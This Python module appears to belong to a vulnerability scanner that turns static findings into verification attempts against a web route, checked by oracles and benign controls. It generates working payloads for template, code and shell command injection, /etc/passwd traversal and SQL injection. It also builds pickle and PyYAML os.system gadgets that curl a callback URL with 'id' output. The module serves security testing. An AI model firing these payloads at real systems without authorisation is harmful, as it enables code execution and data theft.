"""Build an exploitation plan from a static finding.

A :class:`Plan` is a set of candidate :class:`Attempt`\\ s (each an HTTP request
that places a payload at one injection point) plus the single :class:`Oracle`
they are all checked against. The verifier tries attempts in order; the first
whose response satisfies the oracle is re-run as a *control* with a benign value
at the same point to rule out a coincidence.

Injection points are derived from the route: templated path segments, then query
parameters named after the handler's attacker-bound parameters, then common
parameter names, then the request body for non-GET routes.
"""
from __future__ import annotations

from dataclasses import dataclass, field
from typing import Optional

from .finding import Finding, Route, VulnClass
from .oracle import (
    Canary,
    CallbackReceived,
    ComputedResponse,
    ContentInResponse,
    Oracle,
    PASSWD_NEEDLE,
    SqlErrorSignature,
)


# A benign value used for the negative control. Distinctive enough to find in the
# control response, structurally harmless (no template/shell/path metacharacters).
BENIGN_VALUE = "pyspxbenign1234"


@dataclass
class Request:
    """A concrete HTTP request relative to the target's base URL."""

    method: str
    path: str
    query: dict[str, str] = field(default_factory=dict)
    form: Optional[dict[str, str]] = None
    json_body: Optional[dict] = None
    headers: dict[str, str] = field(default_factory=dict)
    # Raw request body (for deserialization sinks that read the body directly).
    raw_body: Optional[bytes] = None
    raw_content_type: str = "application/octet-stream"

    def curl(self, base_url: str) -> str:
        """A copyable curl command (payload shown literally)."""
        import shlex
        import urllib.parse

        url = base_url.rstrip("/") + self.path
        if self.query:
            url += "?" + urllib.parse.urlencode(self.query)
        parts = ["curl", "-sS", "-X", self.method, shlex.quote(url)]
        for k, v in self.headers.items():
            parts += ["-H", shlex.quote(f"{k}: {v}")]
        if self.form:
            for k, v in self.form.items():
                parts += ["--data-urlencode", shlex.quote(f"{k}={v}")]
        if self.json_body is not None:
            import json as _json

            parts += ["-H", "Content-Type: application/json", "--data", shlex.quote(_json.dumps(self.json_body))]
        if self.raw_body is not None:
            import base64

            b64 = base64.b64encode(self.raw_body).decode()
            parts += ["-H", shlex.quote(f"Content-Type: {self.raw_content_type}"),
                      "--data-binary", shlex.quote("@-")]
            return f"echo {shlex.quote(b64)} | base64 -d | " + " ".join(parts)
        return " ".join(parts)


@dataclass
class InjectionPoint:
    """Where in the request a value is placed."""

    kind: str  # "path" | "query" | "form" | "json" | "raw"
    name: str
    method: str
    path_template: str  # Flask/FastAPI template; concrete rendering done per value
    route: Route
    content_type: str = "application/octet-stream"  # for "raw"

    def describe(self) -> str:
        return f"{self.kind}:{self.name}"

    def build(self, value: str) -> Request:
        """Render a concrete request with *value* at this injection point."""
        subs: dict[str, str] = {}
        query: dict[str, str] = {}
        form: Optional[dict[str, str]] = None
        json_body: Optional[dict] = None
        raw_body: Optional[bytes] = None
        if self.kind == "path":
            subs[self.name] = value
        elif self.kind == "query":
            query[self.name] = value
        elif self.kind == "form":
            form = {self.name: value}
        elif self.kind == "json":
            json_body = {self.name: value}
        elif self.kind == "raw":
            raw_body = value.encode("latin-1") if isinstance(value, str) else value
        # Fill any other path placeholders with a harmless default.
        path = self.route.concrete_path(subs) if self.route.path else (self.path_template or "/")
        return Request(method=self.method, path=path, query=query, form=form,
                       json_body=json_body, raw_body=raw_body, raw_content_type=self.content_type)


@dataclass
class Attempt:
    point: InjectionPoint
    payload: str  # attacker value placed at the point
    note: str = ""
    # When set, this attempt is checked against its own oracle instead of the
    # plan's shared oracle (out-of-band callback classes need a per-attempt token).
    oracle: Optional[Oracle] = None
    # A benign control value for this specific attempt (defaults to BENIGN_VALUE).
    control_value: str = BENIGN_VALUE

    def exploit_request(self) -> Request:
        return self.point.build(self.payload)

    def control_request(self) -> Request:
        return self.point.build(self.control_value)


@dataclass
class Plan:
    vuln_class: VulnClass
    oracle: Oracle
    attempts: list[Attempt]
    cia: list[str]
    canary: Canary

    @property
    def empty(self) -> bool:
        return not self.attempts


# ── Payload generators per class ─────────────────────────────────────────────
# Each returns (payload, note). The oracle is created once per plan with the
# shared canary so every attempt is checked for the same product/needle.


def _ssti_payloads(canary: Canary) -> list[tuple[str, str]]:
    a, b = canary.a, canary.b
    return [
        ("{{%d*%d}}" % (a, b), "Jinja2 expression"),
        ("{{ %d*%d }}" % (a, b), "Jinja2 expression (spaced)"),
        ("${%d*%d}" % (a, b), "Mako/JS-template expression"),
        ("#{%d*%d}" % (a, b), "Ruby/EL-style expression"),
    ]


def _code_injection_payloads(canary: Canary) -> list[tuple[str, str]]:
    a, b = canary.a, canary.b
    return [
        ("%d*%d" % (a, b), "bare Python arithmetic expression"),
        ("str(%d*%d)" % (a, b), "Python expression returning the product as text"),
        ("__import__('sys') and %d*%d" % (a, b), "expression forcing evaluation"),
    ]


def _command_injection_payloads(canary: Canary) -> list[tuple[str, str]]:
    # Shell arithmetic $((a*b)) — the shell computes the product; we never send it.
    expr = "$((%d*%d))" % (canary.a, canary.b)
    return [
        (";echo %s" % expr, "command separator ;"),
        ("| echo %s" % expr, "pipe"),
        ("$(echo %s)" % expr, "command substitution"),
        ("`echo %s`" % expr, "backtick substitution"),
        ("& echo %s" % expr, "background &"),
        ("\n echo %s" % expr, "newline injection"),
    ]


def _path_traversal_payloads() -> list[tuple[str, str]]:
    return [
        ("../../../../../../../../etc/passwd", "deep ../ traversal"),
        ("....//....//....//....//etc/passwd", "doubled ../ filter bypass"),
        ("..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "url-encoded traversal"),
        ("/etc/passwd", "absolute path"),
    ]


def _sqli_payloads() -> list[tuple[str, str]]:
    """Quote-breakers that elicit a backend SQL error (error-based oracle)."""
    return [
        ("'", "single quote"),
        ("\"", "double quote"),
        ("')", "quote + paren"),
        ("'--", "quote + comment"),
        ("' OR '1'='1", "always-true string breakout"),
        ("1 OR 1=1", "numeric always-true"),
        ("') OR ('1'='1", "paren string breakout"),
    ]


def _pickle_callback_payload(callback_url: str) -> bytes:
    """A pickle whose ``__reduce__`` makes the unpickler fetch *callback_url*.

    Uses the standard ``os.system`` + ``curl`` gadget — the same primitive a real
    attacker would use, so a sink that unpickles attacker bytes runs it. Appends
    ``id`` output to the callback path so the oracle can require ``uid=``.
    """
    import os
    import pickle

    cmd = f"curl -s {callback_url}/$(id|tr ' ' '_') || wget -qO- {callback_url}/$(id|tr ' ' '_')"

    class _Exploit:
        def __reduce__(self):
            return (os.system, (cmd,))

    return pickle.dumps(_Exploit())


def _yaml_callback_payload(callback_url: str) -> str:
    """A PyYAML ``unsafe_load`` gadget invoking ``os.system`` to hit the marker."""
    cmd = f"curl -s {callback_url}/$(id|tr ' ' '_')"
    return "!!python/object/apply:os.system\n- " + repr(cmd) + "\n"


import re as _re

# Request accessors whose string key names an attacker-controlled parameter.
_REQUEST_PARAM_RE = _re.compile(
    r"request\.(?:args|form|values|json|cookies|headers|GET|POST|data)"
    r"(?:\.get)?\(\s*['\"]([^'\"]+)['\"]"
    r"|request\.(?:args|form|values|GET|POST)\[\s*['\"]([^'\"]+)['\"]\s*\]"
)


def extract_request_params(source: str, handler_line: Optional[int], window: int = 60) -> list[str]:
    """Scan a handler's body for the names it reads from the request.

    This recovers the actual query/form/body parameter names (``request.args.get
    ("nombre")``) that the static finding does not carry, so the verifier injects
    at the real parameter instead of guessing common names.
    """
    if not source:
        return []
    lines = source.splitlines()
    if handler_line and 1 <= handler_line <= len(lines):
        segment = "\n".join(lines[handler_line - 1: handler_line - 1 + window])
    else:
        segment = source
    names: list[str] = []
    for m in _REQUEST_PARAM_RE.finditer(segment):
        name = m.group(1) or m.group(2)
        if name and name not in names:
            names.append(name)
    return names


def _candidate_points(finding: Finding) -> list[InjectionPoint]:
    """Ordered injection points for a finding's route.

    Path parameters first (most direct), then query params named after the
    handler's attacker-bound parameters, then a handful of common names, then the
    body for non-GET methods.
    """
    route = finding.route
    assert route is not None
    points: list[InjectionPoint] = []
    method = route.methods[0] if route.methods else "GET"
    template = route.path or "/"

    # 1) templated path segments
    for pname in route.path_params:
        points.append(InjectionPoint("path", pname, method, template, route))

    # 2) query params named after the handler's bound parameters (minus path vars)
    seen = set(route.path_params)
    for pname in route.entry_params:
        if pname in seen:
            continue
        seen.add(pname)
        points.append(InjectionPoint("query", pname, "GET", template, route))

    # 3) common parameter names as a fallback
    for pname in (
        "q", "name", "input", "data", "cmd", "command", "path", "file", "filename",
        "url", "uri", "id", "host", "expr", "eval", "code", "template", "content",
        "text", "msg", "message", "search", "query", "target", "dest", "redirect", "page",
    ):
        if pname in seen:
            continue
        seen.add(pname)
        points.append(InjectionPoint("query", pname, "GET", template, route))

    # 4) body for methods that carry one
    body_methods = [m for m in route.methods if m in ("POST", "PUT", "PATCH")]
    for m in body_methods:
        for pname in (route.entry_params or ["data", "name", "input"]):
            points.append(InjectionPoint("form", pname, m, template, route))
            points.append(InjectionPoint("json", pname, m, template, route))
    return points


_ALL_CIA = ["confidentiality", "integrity", "availability"]


def _body_points(finding: Finding, include_raw: bool = False) -> list[InjectionPoint]:
    """Body injection points (form/json, and optionally a raw body) for the
    route's write methods, defaulting to POST when the route is GET-only."""
    route = finding.route
    assert route is not None
    methods = [m for m in route.methods if m in ("POST", "PUT", "PATCH")] or ["POST"]
    names = route.entry_params or ["data", "payload", "body", "obj"]
    template = route.path or "/"
    pts: list[InjectionPoint] = []
    for m in methods:
        if include_raw:
            pts.append(InjectionPoint("raw", "body", m, template, route))
        for pname in names:
            pts.append(InjectionPoint("form", pname, m, template, route))
            pts.append(InjectionPoint("json", pname, m, template, route))
    return pts


def build_plan(finding: Finding, marker=None) -> Optional[Plan]:
    """Produce a dynamic-exploitation plan, or None if the class/route is
    unsupported (the verifier records that as SKIPPED, never a false positive).

    *marker* is a :class:`~pyspector.verify.marker.MarkerService` used by the
    out-of-band classes (SSRF, deserialization). When it is absent those classes
    cannot be proven and return None.
    """
    if not finding.reachable_over_http:
        return None
    canary = Canary.fresh()
    points = _candidate_points(finding)
    if not points:
        return None

    vc = finding.vuln_class

    if vc is VulnClass.SSTI:
        oracle: Oracle = ComputedResponse(canary, "jinja")
        payloads = _ssti_payloads(canary)
        cia = list(_ALL_CIA)  # SSTI → RCE
    elif vc is VulnClass.CODE_INJECTION:
        oracle = ComputedResponse(canary, "python")
        payloads = _code_injection_payloads(canary)
        cia = list(_ALL_CIA)
    elif vc is VulnClass.COMMAND_INJECTION:
        oracle = ComputedResponse(canary, "shell")
        payloads = _command_injection_payloads(canary)
        cia = list(_ALL_CIA)
    elif vc is VulnClass.PATH_TRAVERSAL:
        oracle = ContentInResponse(PASSWD_NEEDLE, "/etc/passwd")
        payloads = _path_traversal_payloads()
        cia = ["confidentiality"]
    elif vc is VulnClass.SQL_INJECTION:
        # Error-based: provable even against an embedded SQLite, no DB service.
        oracle = SqlErrorSignature()
        payloads = _sqli_payloads()
        cia = ["confidentiality", "integrity"]
    elif vc is VulnClass.SSRF:
        if marker is None:
            return None
        return _callback_plan(finding, points, marker, kind="ssrf", cia=["confidentiality"], canary=canary)
    elif vc is VulnClass.DESERIALIZATION:
        if marker is None:
            return None
        # Most deserialization sinks read the raw body, so try it first.
        deser_points = _body_points(finding, include_raw=True) + points
        return _callback_plan(finding, deser_points, marker, kind="deser", cia=list(_ALL_CIA), canary=canary)
    else:
        return None

    attempts = [Attempt(point, payload, note) for point in points for payload, note in payloads]
    return Plan(vuln_class=vc, oracle=oracle, attempts=attempts, cia=cia, canary=canary)


def _callback_plan(finding: Finding, points, marker, kind: str, cia, canary) -> Plan:
    """Build a plan whose attempts each carry a unique marker token and oracle.

    SSRF places the marker URL at an injection point; deserialization places a
    pickle/YAML gadget that fetches the marker. The oracle fires only when that
    exact token reaches the marker — an out-of-band proof the code ran.
    """
    attempts: list[Attempt] = []
    for point in points:
        token = marker.new_token()
        oracle = CallbackReceived(marker, token, label=kind, require_substring="uid=" if kind == "deser" else "")
        if kind == "ssrf":
            payload = marker.url_for(token)
            note = "marker URL fetch"
            attempts.append(Attempt(point, payload, note, oracle=oracle, control_value=BENIGN_VALUE))
        else:  # deser
            url = marker.url_for(token)
            if point.name == "body" and point.kind == "raw":
                point.content_type = "application/octet-stream"
                payload = _pickle_callback_payload(url).decode("latin-1")
                note = "pickle os.system gadget (raw body)"
            else:
                # YAML gadget travels as text through form/json/query fields.
                payload = _yaml_callback_payload(url)
                note = "yaml unsafe_load gadget"
            attempts.append(Attempt(point, payload, note, oracle=oracle, control_value=BENIGN_VALUE))
    return Plan(vuln_class=finding.vuln_class, oracle=CallbackReceived(marker, "none", kind), attempts=attempts, cia=cia, canary=canary)
